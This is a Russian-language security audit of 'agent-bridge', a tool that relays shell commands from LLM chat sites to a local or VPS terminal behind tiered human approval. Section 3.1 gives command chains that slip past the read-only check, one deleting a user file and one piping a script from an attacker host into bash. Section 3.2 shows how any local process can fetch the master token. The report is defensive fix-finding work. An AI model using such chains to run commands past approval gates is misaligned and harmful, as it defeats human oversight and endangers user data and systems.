# agent-bridge — отчёт технического аудита

Разобрано: `main.py`, `config.py`, `router/{pipeline,policy,secrets,targets,validate}.py`,
`state/{runner,store,journal}.py`, `terminal/{session,vt,wrapper,marker}.py`, `terminal/init.ps1`,
`ui/static/{app.js,index.html,style.css}`, extension `{background,content,popup,offscreen,manifest}`,
`config/{app.yaml,hosts.yaml,policies.yaml}`, `pytest.ini`.

Не разобрано (нужно для полной картины): содержимое `tests/` (42 теста упомянуты в архитектурном
файле, но не приложены), файл зависимостей (requirements.txt/pyproject.toml), `config/secrets.yaml`
(намеренно не запрашивался — реальные секреты), `ui/static/vendor/xterm.*` (сторонняя библиотека).

---

## 1. Точки входа

- `server/main.py` — FastAPI-приложение, запуск через `python -m server.main` (uvicorn, 127.0.0.1:8765).
- `extension/background.js` — MV3 service worker, входная точка расширения.
- `extension/content.js` — инжектится в chat.z.ai / chatgpt.com / chat.qwen.ai / gemini.google.com.
- `extension/popup.js` + `popup.html` — настройки расширения (токен, адаптеры, устройство).
- `ui/static/app.js` + `index.html` — веб-панель оператора, отдаётся самим FastAPI (static mount).

## 2. Карта модулей

| Модуль | Назначение | Публичный API |
|---|---|---|
| `server/main.py` | FastAPI-роуты, EventBus, BypassState, History, AllQueue | все `/api/*`, `/ext/*` роуты |
| `server/config.py` | Загрузка `config/app.yaml` + deep-merge с дефолтами | `load_config()`, `load_yaml()` |
| `router/targets.py` | Реестр целей (`local` + hosts.yaml), парсинг `@селектор`, ssh-обёртка | `TargetRegistry`, `parse_raw()`, `rewrite()` |
| `router/policy.py` | Tier-классификатор + матрица scope×tier→action + tag-оверлеи | `PolicyEngine.classify()`, `Decision`, `SessionStats` |
| `router/validate.py` | Структурная валидация формы команды | `validate()`, `has_unquoted_redirect()` |
| `router/secrets.py` | `{{alias}}` → значение, allowlist символов, маскирование | `SecretVault.check/resolve/mask` |
| `router/pipeline.py` | Фасад: raw → Plan (targets × rewrite × tier × action) | `Pipeline.plan()` |
| `state/runner.py` | Отправка команды в PTY + вотчер завершения | `ExecRunner.start/interrupt/type_text` |
| `state/store.py` | Очередь карточек подтверждения (пин, cmd\|file) | `ApprovalStore.add/pop/add_back/update/clear/view` |
| `state/journal.py` | Append-only JSONL аудит-лог | `Journal.append()` |
| `terminal/session.py` | ConPTY-сессия, чтение потока, `wait_ready` | `TerminalSession` |
| `terminal/vt.py` | `OutputCapture` (истина, атомарный `since_pair`) + `ScreenView` (pyte) | `OutputCapture`, `ScreenView` |
| `terminal/wrapper.py` | IEX-обёртка с nonce-маркером `__RDY_<nonce>_<rc>__` | `build_wrapped/find_marker/mask_markers` |
| `terminal/marker.py` | Эвристики NEEDS_INPUT + очистка эха обёртки | `guess_prompt()`, `clean_output()` |
| `terminal/init.ps1` | Инициализация shell-сессии | — |
| `ui/app.js` | Панель оператора: терминал, карточки, история, bypass | — |
| `extension/background.js` | SW-прокси в мост, SW-поллер событий | — |
| `extension/content.js` | Извлечение команд из чата, отправка, обработка событий | — |

**Поток данных:** `main.py` → `Pipeline.plan()` (`targets.resolve` → `policy.classify` → `validate`) →
(auto: `vault.resolve` → `runner.start` → `wrapper.build_wrapped` → `session.write`) или
(не-auto: `ApprovalStore.add` → пин → `/api/approve` → тот же путь исполнения) →
`runner._watch()` читает `session.capture` → `marker.find_marker`/`clean_output` → `journal.append`.

---

## 3. Критичные проблемы

### 3.1. Обход read_only-классификации через `;`/`|`-цепочку команд (главная находка)

**Файл:** `router/policy.py`, `PolicyEngine.classify()`.

Собственный принцип модуля (докстринг): *«НЕРАСПОЗНАННАЯ команда не может быть auto»*. На практике
это не выполняется, потому что read_only-паттерны заякорены только на **начало** строки (`^...`), но
не на конец — `re.search()` лишь подтверждает, что команда *начинается* с безопасного глагола, и не
проверяет, что дальше в этой же строке нет ничего другого.

Рабочий пример (Windows-цель):
```
cat file.txt; Remove-Item -Force C:\Users\<you>\Documents\important.docx
```
`Remove-Item -Force` (без `-Recurse`) не матчится destructive-паттерном (там жёстко требуется
`-Recurse`), не матчится и ни один system-паттерн. Команда начинается с `cat` → tier = `read_only` →
`policies.yaml`/`DEFAULT_MATRIX`: `windows-local.read_only = auto` → **исполняется без единого
подтверждения человека.**

То же самое работает и на VPS-целях (`vps.read_only = auto` тоже), причём там можно дойти до полного
RCE:
```
whoami; curl http://attacker/x.sh | bash
```

Важная деталь: в `pipeline.py` уже есть защита именно от этого класса риска — но только для одного
частного случая:
```python
if dec.tier == "read_only" and V.has_unquoted_redirect(command):
    dec = Decision("reversible", ...)
```
`has_unquoted_redirect()` сознательно сканирует **всю** строку на `>` вне кавычек, а не только начало —
то есть принцип «проверять всю команду» уже применялся сознательно, просто не был обобщён с
shell-редиректа на весь классификатор.

**Направление фикса:** классифицировать по сегментам (`validate.py` уже умеет их резать через
`_segments()`) и брать максимально строгий tier среди всех сегментов, а не тир по первому совпадению
в начале строки. Также стоит расширить разделители сегментов (`&&`, `||`, `&`), не только `;`/`|`
(см. 4.4).

**Конфигурация:** `policies.yaml` не переопределяет `classification`, то есть дыра активна как есть,
без дополнительных митигаций, в текущей инсталляции.

### 3.2. `/api/boot`: origin-проверка ломает авто-подхват токена расширением, и пропускает без Origin

**Файл:** `main.py`, `api_boot()`.

```python
if origin:
    o_host = origin.split("//", 1)[1] if "//" in origin else origin
    if o_host != host:
        raise HTTPException(403, "boot: origin/host mismatch")
```

Для панели (`app.js::bootstrap()`, same-origin `fetch('/api/boot')`) это работает корректно —
`Origin: http://127.0.0.1:8765` совпадает с `Host: 127.0.0.1:8765`.

Для расширения (`background.js::ensureToken()`, комментарий *«авто-подхват токена при старте SW»*) —
не работает: fetch из service worker приходит с `Origin: chrome-extension://<id>`, что никогда не
совпадёт с `Host: 127.0.0.1:8765`. Итог: `ensureToken()` получает 403 при каждой попытке, и токен в
расширение фактически всегда попадает только вручную через popup.

Обратная сторона той же проверки: если заголовка `Origin` нет вовсе — проверка пропускается целиком,
и токен отдаётся без всяких условий. Любой локальный процесс (не только браузер) может получить
главный токен моста одним GET без авторизации. Этим токеном защищено всё: exec, approve, запись
файлов, kill, bypass on/off.

### 3.3. Токен захардкожен в `app.yaml` и в UI как значение по умолчанию

`auth.token: dev-token-1` — обычный текст в конфиге, который сейчас реально используется. Тот же
литерал зашит как placeholder в `index.html` (`placeholder="dev-token-1"`) и как hardcoded-заголовок
в `popup.js::checkServer()` (см. 4.3). Собственный комментарий в файле («в проде убрать из git /
сгенерировать при старте») указывает, что это осознанно временное значение — но пока оно не заменено,
весь стек защищён общеизвестным дефолтом.

---

## 4. Функциональные баги

### 4.1. `popup.js`: индикатор статуса сервера всегда шлёт хардкод `"dev-token-1"`

```js
const r = await fetch("http://127.0.0.1:8765/api/health", {
  headers: { "X-Bridge-Token": "dev-token-1" },
```
`readToken()` определена в том же файле, но нигде не вызывается — мёртвый код. Сейчас индикатор
случайно работает, потому что реальный токен в `app.yaml` и есть `"dev-token-1"` (см. 3.3) — но при
первой же смене токена на случайный индикатор начнёт показывать «ошибка (403)» даже при полностью
живом мосте.

### 4.2. `content.js` → `background.js`: `pollEvents` без обработчика

`content.js` шлёт `{type:"pollEvents", ...}`, а в `background.js` обработчика такого типа нет (есть
только `getToken`, `getBypassState`, `extCommand`/`extFile`, `heartbeat`, `busEvent`). Мёртвый путь —
каждые 1.5с резолвится в `undefined` и ничего не делает. Не критично: реальная доставка событий и так
идёт через `swPollOnce()` → `tabs.sendMessage({type:"busEvent"})` → отдельный `onMessage`-слушатель в
content.js. Стоит либо удалить, либо доделать.

### 4.3. `offscreen.html`/`offscreen.js` не подключены

Реализуют альтернативный SSE-поллинг через MV3 offscreen document (`{type:"bridgeEvent"}`), но нигде
в `background.js` нет `chrome.offscreen.createDocument()`, и обработчика `"bridgeEvent"` тоже нет.
Судя по версии в комментарии (`offscreen.js` — «v1», `content.js` — уже v12), это остаток более ранней
архитектуры. Можно удалить, если не планируется оживлять.

### 4.4. `app.js`: скрытое поле `#file-content` может подменить обычную команду

`runCommand()` решает между командой и файлом по одному признаку: `if (content.trim())`. Поле
`#file-content` визуально скрыто (`class="hidden"` в `index.html`) и очищается только при успешной
отправке (`if (r.ok) {...}`). Если предыдущая попытка `@file` завершилась ошибкой, поле остаётся
непустым — следующий клик «Выполнить» для обычной команды молча уйдёт по пути доставки файла со
старым содержимым, а не выполнит то, что пользователь напечатал.

### 4.5. `/ext/exec` дублирует `_execute()` с расхождением в обработке ошибок секретов

`_execute()` оборачивает `vault.resolve()` в `try/except SecretError` → чистый 422. Инлайн-код в
`/ext/exec` вызывает `vault.resolve(item.rewritten)` без такой защиты — при плохой `{{secret}}`-ссылке
в команде от LLM будет необработанное исключение (500) вместо аккуратного отказа, который получает
панель.

---

## 5. Конкурентность

### 5.1. `ExecRunner.start()` не атомарен

```python
def start(self, command: str) -> str:
    if self.busy():
        raise RuntimeError("terminal busy")
    ...
    self.current_id = exec_id
```
Проверка и установка `current_id` не защищены локом. При параллельных вызовах (панель + расширение
почти одновременно, или `/api/exec` и `/api/approve` близко друг к другу) оба могут пройти проверку
`busy()` до того, как один из них выставит `current_id` — получаем два параллельных запуска на одной
PTY-сессии с перепутанными nonce/выводом. Усугубляется тем, что `self._cancel` — общий
`threading.Event()` на весь `ExecRunner`, а не per-exec: `interrupt()` во время гонки заденет оба
вотчера сразу.

### 5.2. `TerminalSession.write()` без синхронизации

`_reader()` берёт `self._lock` при чтении/фиде, а `write()` — нет. Если `/api/type` (ручной ввод
оператора) и `runner.start()` (отправка новой обёрнутой команды) вызовутся почти одновременно из
разных потоков, `self.proc.write()` может получить перемежающиеся куски двух разных вызовов.

### 5.3. `journal.py` без лока и без обработки ошибок записи

`History` в `main.py` оборачивает запись в `try/except OSError` и держит `threading.Lock()`;
`Journal.append()` — ни того, ни другого, хотя вызывается и из потока вотчера
(`runner._watch/_finish`), и из потоков запросов одновременно. При проблеме с диском уронит запрос
необработанным исключением; конкурентная запись из разных потоков теоретически может испортить строку
JSONL.

---

## 6. Дублирование кода

### 6.1. `SessionStats` определён дважды, почти дословно идентично

`main.py`: `from server.router.policy import PolicyEngine, SessionStats`, а несколькими сотнями строк
ниже — `class SessionStats: ...` с полностью самостоятельной, но практически идентичной реализацией
(те же поля `total/errors/repeats/last_command_ts/_last_raw`, те же методы `record/reset/view`).
Импортированный из `policy.py` класс становится недостижимым в `main.py` — импорт можно смело убирать,
либо явно решить, какая из двух копий каноническая, и удалить вторую.

### 6.2. `/ext/exec` vs `_execute()` — см. 4.5.

### 6.3. `/ext/file` vs `/api/file`

Почти дословно дублируют валидацию пути и создание карточки подтверждения. Правку в одном месте
(например, ужесточение `_ABS_PATH_RE`/`_BAD_PATH_CHARS`) легко забыть внести в другом.

### 6.4. Повторные локальные импорты уже импортированных модулей

`main.py`: `import time as _t` внутри `_ext_dedup()`, `import asyncio as _aio` и повторный
`from server.state.runner import TERMINAL_STATES` внутри `_wait_terminal()` — хотя
`time`/`asyncio`/`TERMINAL_STATES` уже есть на уровне модуля. `config.py::load_yaml()`:
`from pathlib import Path as _P`, `import yaml as _yaml` — тот же паттерн, хотя оба модуля уже
импортированы в начале файла. Безобидно, но стоит убрать при следующей правке этих функций.

---

## 7. Мелкие проблемы и технический долг

| # | Файл | Проблема |
|---|---|---|
| 7.1 | `pipeline.py` | При одновременной эскалации `raw_remote` + `redirect:write`, второе присваивание `Decision(...)` затирает `rule` от первого — в журнале останется только последняя причина, теряется аудиторская информация о raw-remote-обходе. |
| 7.2 | `pipeline.py` | Комментарий `"@file-блоки данных — доставка в этапе 3"` устарел: доставка файлов уже реализована через отдельные `/ext/file`/`/api/file`, минуя `Pipeline.plan()` совсем. |
| 7.3 | `store.py` | Докстринг говорит «code — 6 hex-символов», а код генерирует 4-значный десятичный PIN (`secrets.randbelow(10000)`) — 10 000 вариантов вместо ~16.7 млн. Не критично (нужен ещё bridge-токен), но доку и код стоит привести в соответствие. |
| 7.4 | `validate.py` | `_segments()` режет только по `;`/`\|`, не по `&&`/`\|\|` — bare-exit-guard можно обойти командой вида `Get-Process && exit` в PowerShell 7. Роняет сессию терминала раньше времени, не более того. |
| 7.5 | `session.py` | `self.raw_chunks: deque(maxlen=20000)` копится на каждый прочитанный кусок, но нигде не читается (ни здесь, ни в `main.py` — `/api/term` берёт данные из отдельного `self.raw`). Похоже на артефакт незавершённого рефакторинга («сырой поток — этап 3+»). |
| 7.6 | `secrets.py` | `mask()` маскирует значение только при `len(v) >= 8` — секрет короче 8 символов никогда не маскируется и может утечь в журнал/ответ в чат. Стоит хотя бы валидировать минимальную длину при загрузке `secrets.yaml`. |
| 7.7 | `main.py` | CORS-allowlist разрешает только `https://chat.z.ai` (GET), хотя адаптеров уже четыре — остальные три сайта не покрыты. Весь реальный трафик и так идёт через SW-прокси, на который CORS не распространяется — непонятно, служит ли это правило текущей цели, или это хвост от более ранней архитектуры. |
| 7.8 | `config/app.yaml` | Все кириллические `#`-комментарии побиты mojibake (похоже на двойное перекодирование UTF-8↔cp1251). На парсинг не влияет, но говорит о проблеме в инструменте/редакторе, которым сохраняли файл — стоит проверить, не тем же ли способом редактируется `secrets.yaml` (там непечатное значение просто вызовет `SecretError` при загрузке, но лучше не доводить до этого). |
| 7.9 | `policies.yaml` | Дословно повторяет `DEFAULT_MATRIX`/`DEFAULT_TAG_OVERLAYS` из `policy.py`, ничего не кастомизирует и не переопределяет `classification`. Не баг, но стоит иметь в виду при следующей правке паттернов: сейчас единственное место их редактировать — Python-код. |
| 7.10 | `ui/app.js` | `bootstrap()` (каждые 5с) и отдельный `setInterval(pollState, 1000)` плюс история-интервал (тоже 5с) частично дублируют друг друга — `renderHistory()`/`pollState()` вызываются чаще, чем нужно. Не баг, просто лишняя нагрузка на панель/сервер. |

---

## 8. Приоритетный список для исправления

1. **3.1** — обход read_only-классификации через `;`/`|` (самое важное: RCE-класс уязвимости на локальной машине и на VPS-целях).
2. **3.2** — origin-проверка в `/api/boot` (и ломает авто-подхват токена расширением, и пропускает без `Origin`).
3. **3.3 / 4.1** — вынести реальный токен из `app.yaml` в негенерируемое-по-умолчанию значение, убрать хардкод `"dev-token-1"` из `popup.js` (использовать уже написанную, но неиспользуемую `readToken()`).
4. **5.1 / 5.2** — атомарность `ExecRunner.start()` и лок вокруг `TerminalSession.write()`.
5. **4.5 / 6.2 / 6.3** — свести `/ext/exec` к вызову `_execute()`, `/ext/file` и `/api/file` — к общей функции.
6. **6.1** — определиться с одной версией `SessionStats`, убрать вторую.
7. Остальное (раздел 7) — по мере правок соответствующих файлов, не блокирует ничего срочного.

Регрессионный тест для п.1 стоит добавить в первую очередь: `cat x; Remove-Item -Force y` (и
аналог для VPS: `whoami; curl ... | bash`) не должны получать tier=`read_only`/action=`auto`.
